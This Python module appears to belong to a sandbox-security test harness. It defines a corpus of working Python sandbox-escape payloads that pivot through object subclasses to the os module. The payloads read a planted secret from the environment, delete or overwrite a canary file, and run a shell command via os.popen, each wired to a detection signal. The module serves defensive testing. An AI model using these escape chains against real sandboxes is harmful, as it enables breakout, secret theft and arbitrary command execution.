"""Active escape payloads: ones that *do* something, not just retrieve a gadget.

The original PAYLOAD_CORPUS proves the static analyzer flags dangerous patterns,
but its payloads only *fetch* a dangerous object (``....__subclasses__()``) and
stop there. They never read the secret marker, never touch the canary file, and
never load a forbidden module -- so none of the three oracle signals could ever
fire, even against a sandbox with no protection at all. That means the dynamic
side was never actually tested for a true positive.

These payloads close that gap. Each one pivots to the real ``os`` module and then
performs a real, observable effect wired to one of the oracle's three signals:

  * deletes / overwrites the canary file   -> canary signal
  * reads the secret marker from the env    -> marker-leak signal
  * runs a shell command via os.popen       -> forbidden-module signal (subprocess)

They are written to run under the ``weak`` guard profile (raw ``getattr`` exposed),
where the escape genuinely succeeds, so the oracle has a true positive to catch.
Under the ``default`` profile RestrictedPython blocks the pivot and nothing fires.
The canary path and marker value are read from the environment the harness sets.
"""

from __future__ import annotations

# Reusable pivot, built with getattr() so it works under the "weak" profile:
#   () -> __class__ -> __bases__[0] (object) -> __subclasses__()
#      -> os._wrap_close -> __init__.__globals__ -> sys.modules['os']
_FIND_WRAP = (
    "[c for c in getattr(getattr(getattr((), '__class__'), '__bases__')[0], "
    "'__subclasses__')() if 'wrap_close' in str(c)][0]"
)
_OS = (
    f"getattr(getattr({_FIND_WRAP}, '__init__'), '__globals__')"
    f"['sys'].modules['os']"
)
_ENVGET = f"getattr(getattr({_OS}, 'environ'), 'get')"


ACTIVE_PAYLOAD_CORPUS = [
    {
        # Reads the secret marker out of the environment and returns it, so the
        # value lands in the child's output -> marker-leak signal fires.
        "code": f"{_ENVGET}('SEF_MARKER_VALUE')",
        "technique": "active_marker_leak",
        "expected_signal": "marker_leaked",
        "source": "pivot to os.environ, read the planted secret",
    },
    {
        # Deletes the canary file by its env-provided path -> canary signal.
        "code": f"getattr({_OS}, 'remove')({_ENVGET}('SEF_CANARY_PATH'))",
        "technique": "active_canary_delete",
        "expected_signal": "canary",
        "source": "pivot to os.remove, delete the tripwire file",
    },
    {
        # Runs a real shell command; os.popen pulls in subprocess, which was not
        # loaded before the payload ran -> forbidden-module signal.
        "code": f"getattr(getattr({_OS}, 'popen')('echo sef-escaped'), 'read')()",
        "technique": "active_shell_command",
        "expected_signal": "forbidden_modules",
        "source": "pivot to os.popen, run a shell command",
    },
    {
        # Multi-statement variant: binds intermediates across lines, then both
        # overwrites the canary AND leaks the marker. Exercises the harness's
        # multi-statement path as well as two signals at once.
        "code": (
            f"osmod = {_OS}\n"
            f"fd = getattr(osmod, 'open')("
            f"getattr(getattr(osmod, 'environ'), 'get')('SEF_CANARY_PATH'), "
            f"getattr(osmod, 'O_WRONLY') | getattr(osmod, 'O_TRUNC'))\n"
            f"getattr(osmod, 'write')(fd, b'TAMPERED')\n"
            f"result = getattr(getattr(osmod, 'environ'), 'get')('SEF_MARKER_VALUE')"
        ),
        "technique": "active_multi_statement_canary_and_marker",
        "expected_signal": "canary+marker",
        "source": "multi-statement pivot: overwrite canary, then leak marker",
    },
]
